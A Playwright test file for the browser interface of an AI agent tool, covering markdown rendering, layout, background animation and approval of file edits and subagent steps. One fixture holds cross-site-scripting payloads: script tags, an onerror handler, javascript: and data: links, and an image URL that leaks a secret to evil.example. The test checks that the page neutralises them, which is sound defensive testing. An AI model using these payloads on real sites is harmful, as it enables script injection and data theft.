"""The page itself, in a real Chrome: uv run --with playwright pytest tests/test_page.py"""
import json
import threading

import pytest

from vian import ui

sync = pytest.importorskip("playwright.sync_api", reason="needs playwright and Chrome")

GOOD = """# Title

Some **bold**, *italic* and `code &amp; <b>`. AT&amp;T
next line

- one
  1. inner
- [x] done

| a | b |
|---|--:|
| x<br>y | 2 |

> quoted

```python
print("<hi>")
```

See [the docs](https://example.com/a?b=1&c=2)."""
BAD = """<script>window.hacked = 1</script>
<img src=x onerror="window.hacked = 1">

![pic](https://evil.example/leak?secret=1) [click](javascript:window.hacked=1) [data](data:text/html,<script>1</script>)

[https://google.com](https://evil.example/)

<style>body { display: none }</style><iframe src="https://evil.example"></iframe>"""


@pytest.fixture
def chrome(tmp_path):
    web, address = ui.server(0, tmp_path)
    threading.Thread(target=web.serve_forever, daemon=True).start()
    with sync.sync_playwright() as p:
        browser = p.chromium.launch(channel="chrome")
        tab = browser.new_page()
        tab.asked = []
        tab.on("request", lambda r: tab.asked.append(r.url))
        tab.goto(address)
        yield tab
        browser.close()
    web.shutdown()
    web.server_close()


def show(tab, text):
    tab.evaluate("t => document.body.replaceChildren(markdown(t))", text)
    return tab.locator(".md")


def test_markdown(chrome):
    md = show(chrome, GOOD)
    assert md.locator("h3").inner_text() == "Title" and md.locator("strong").inner_text() == "bold"
    assert md.locator("p code").first.inner_text() == "code &amp; <b>" and "AT&T\nnext line" in md.inner_text()
    assert md.locator("ul > li").count() == 2 and md.locator("ul ol > li").inner_text() == "inner" and "[x] done" in md.inner_text()
    assert md.locator("td").all_inner_texts() == ["x\ny", "2"] and md.locator("blockquote").inner_text() == "quoted"
    assert md.locator(".code pre").inner_text() == 'print("<hi>")' and "python" in md.locator(".code header").inner_text()
    assert md.locator("a").get_attribute("href") == "https://example.com/a?b=1&c=2"


def test_an_ai_cannot_run_code_or_load_anything(chrome):
    md = show(chrome, BAD)
    chrome.wait_for_timeout(300)
    assert chrome.evaluate("window.hacked") is None and not [u for u in chrome.asked if "evil" in u]
    assert md.locator("script, img, style, iframe").count() == 0 and "<script>" in md.inner_text()
    assert [a.get_attribute("href") for a in md.locator("a").all()] == ["https://evil.example/leak?secret=1", "https://evil.example/"]
    assert "https://google.com (evil.example)" in md.inner_text()


@pytest.mark.parametrize("text", [">" * 5000 + "a", "[" * 20000, "*a " * 20000, "x" * 300000, ""])
def test_strange_text_never_breaks_the_page(chrome, text):
    md = show(chrome, text)
    assert md.count() == 1 and (not text or md.inner_text())


@pytest.mark.parametrize("size", [(1440, 700), (900, 700), (390, 700)])
def test_the_title_and_tabs_stay_in_view(chrome, size):
    chrome.set_viewport_size({"width": size[0], "height": size[1]})
    chrome.fill("textarea[name=task]", "Refund order 52\n" * 80)
    chrome.fill("[name=model]", "pretend:refund")
    chrome.click("#new > button")
    chrome.wait_for_selector("#ask", state="visible", timeout=20000)
    for tab in ("#see-chat", "#see-tape", "#see-turn"):
        chrome.click(tab)
        chrome.wait_for_timeout(500)
        chrome.evaluate("""() => { const m = document.getElementById("mid"), talk = m.querySelector("#chat:not([hidden]), #turn:not([hidden]), #tape:not([hidden])");
            talk.style.minHeight = "2000px"; m.scrollTop = 600; window.scrollTo(0, m.offsetTop + 600); }""")
        chrome.wait_for_timeout(200)
        assert abs(chrome.locator("#top").bounding_box()["y"]) < 2
        # Nothing scrolls over it: the tab is what a click there would hit
        assert chrome.evaluate("""s => { const b = document.querySelector(s), r = b.getBoundingClientRect();
            return document.elementFromPoint(r.x + r.width / 2, r.y + r.height / 2) === b; }""", tab)


def test_the_background_moves_only_behind_the_chat_and_can_be_turned_off(chrome):
    errors = []
    chrome.on("pageerror", lambda e: errors.append(str(e)))
    lit = """() => { const c = document.getElementById("life"), d = c.getContext("2d").getImageData(0, 0, c.width, c.height).data;
        let n = 0; for (let i = 3; i < d.length; i += 4) n += d[i] > 0; return n; }"""
    assert not chrome.is_visible("#life")
    chrome.fill("textarea[name=task]", "Refund order 52")
    chrome.fill("[name=model]", "pretend:refund")
    chrome.click("#new > button")
    chrome.wait_for_selector("#ask", state="visible", timeout=20000)
    chrome.wait_for_timeout(500)
    before = chrome.evaluate("cells.join('')")
    chrome.wait_for_timeout(700)
    assert chrome.is_visible("#life") and chrome.evaluate(lit) and chrome.evaluate("cells.join('')") != before
    chrome.click("#see-turn")
    chrome.wait_for_selector("#turn", state="visible")
    assert not chrome.is_visible("#life") and not chrome.is_visible("#life-switch")
    chrome.click("#see-chat")
    chrome.click("#life-switch")
    chrome.wait_for_timeout(200)
    assert chrome.evaluate(lit) == 0
    chrome.reload()
    chrome.wait_for_timeout(300)
    assert not chrome.evaluate("lifeOn") and not errors
    # The rules themselves: a bar of three turns on its side
    assert chrome.evaluate("""() => { wide = tall = 5; age = 0; cells = new Uint8Array(25); cells[11] = cells[12] = cells[13] = 1;
        evolve(); return [7, 12, 17].every(i => cells[i]); }""")


def test_the_background_stays_still_for_people_who_ask_for_less_motion(chrome):
    chrome.emulate_media(reduced_motion="reduce")
    chrome.reload()
    assert not chrome.evaluate("lifeOn")


def begin(chrome, folder, script):
    """Start a chat with a pretend AI that uses the real tools in `folder`."""
    folder.mkdir(exist_ok=True)
    file = folder.parent / "script.json"
    file.write_text(json.dumps(script))
    chrome.fill("textarea[name=task]", "Tidy this up")
    chrome.fill("[name=model]", f"script:{file}")
    chrome.fill("[name=folder]", str(folder))
    chrome.click("#new > button")


def test_a_file_change_is_shown_and_can_be_always_allowed(chrome, tmp_path):
    work = tmp_path / "work"
    work.mkdir()
    (work / "a.txt").write_text("one\ntwo\n")
    todo = [{"text": "look around", "state": "done"}, {"text": "fix <b>it</b>", "state": "doing"}]
    begin(chrome, work, [[["update_todo", {"items": todo}]], [["edit_file", {"path": "a.txt", "old": "two", "new": "2"}]],
                         [["write_file", {"path": "b.txt", "text": "new\n"}]], "All tidy."])
    chrome.wait_for_selector("#ask", state="visible", timeout=20000)
    assert chrome.locator("#question .rust").inner_text().strip() == "-two" and chrome.locator("#question .moss").inner_text().strip() == "+2"
    assert chrome.locator(".todo li").all_inner_texts() == ["[x] look around", "[>] fix <b>it</b>"]
    chrome.click("#always")
    chrome.wait_for_selector(".box.ai", timeout=20000)
    assert (work / "a.txt").read_text() == "one\n2\n" and (work / "b.txt").read_text() == "new\n"
    talk = chrome.locator("#talk").inner_text()
    assert "file changes always allowed" not in talk and "file changes from now on" in talk and "+new" in talk
    assert "file changes" in chrome.locator("#facts").inner_text()


def test_a_picture_is_shown(chrome, tmp_path):
    from PIL import Image
    work = tmp_path / "work"
    work.mkdir()
    Image.new("RGB", (60, 30), "red").save(work / "a.png")
    begin(chrome, work, [[["view_image", {"path": "a.png"}]], "Red."])
    chrome.wait_for_selector(".box.ai", timeout=20000)
    assert chrome.evaluate("document.querySelector('#talk .picture').naturalWidth") == 60
    chrome.click("#see-turn")
    chrome.click(".step:has(span.tool)")
    chrome.wait_for_selector(".behind .picture")
    chrome.click("#all")
    chrome.wait_for_timeout(800)
    assert "characters of picture]" not in chrome.locator("#talk").inner_text()


def test_a_subagents_question_is_answered_in_the_main_chat(chrome, tmp_path):
    work = tmp_path / "work"
    work.mkdir()
    begin(chrome, work, {"": [[["start_subagent", {"name": "writer", "task": "HELP"}]], "All done."],
                         "HELP": [[["write_file", {"path": "new", "text": "x"}]], "Wrote it."]})
    chrome.wait_for_selector("#ask:has-text('Subagent A1 (writer) asks')", timeout=20000)
    chrome.click("#yes")
    chrome.wait_for_selector(".box.ai:has-text('All done.')", timeout=20000)
    assert (work / "new").read_text() == "x"
    chrome.click(".subagent-row")
    chrome.wait_for_selector(".box.ai:has-text('Wrote it.')")
    assert chrome.locator("#delete").is_hidden()
    chrome.click("text=go to the main run")
    chrome.wait_for_selector(".box.ai:has-text('All done.')")
